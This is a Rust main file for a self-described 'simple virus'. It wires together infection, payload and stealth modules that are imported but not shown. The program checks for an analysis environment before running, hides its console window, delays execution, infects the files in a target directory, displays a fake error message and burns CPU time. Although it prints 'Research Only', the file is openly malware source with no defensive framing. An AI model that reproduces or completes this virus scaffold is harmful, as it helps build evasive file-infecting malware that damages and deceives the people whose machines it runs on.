// Simple Virus Main Example - Not Demo Code
// Basic example showing how to use simple virus components

mod simple_infection;
mod simple_payload;
mod simple_stealth;

use simple_infection::SimpleInfection;
use simple_payload::SimplePayload;
use simple_stealth::SimpleVirusStealth;
use std::path::Path;

fn main() {
    println!("Simple Virus Example - Research Only");

    // Initialize components
    let stealth = SimpleVirusStealth::new();
    let infection = SimpleInfection::new();
    let payload = SimplePayload::new();

    // Check if safe to run (basic stealth)
    if !stealth.is_safe_environment() {
        println!("Unsafe environment detected");
        return;
    }

    // Hide console (basic stealth)
    stealth.hide_console();

    // Add delay (basic stealth)
    stealth.add_delay(1000); // 1 second

    // Find and infect files (basic infection)
    let target_dir = Path::new("C:\\temp"); // Example directory
    if target_dir.exists() {
        infection.infect_directory(target_dir);
        println!("Directory infected");
    }

    // Execute simple payloads
    payload.show_fake_error();
    payload.consume_cpu(1); // 1 second CPU consumption

    println!("Simple virus example completed");
}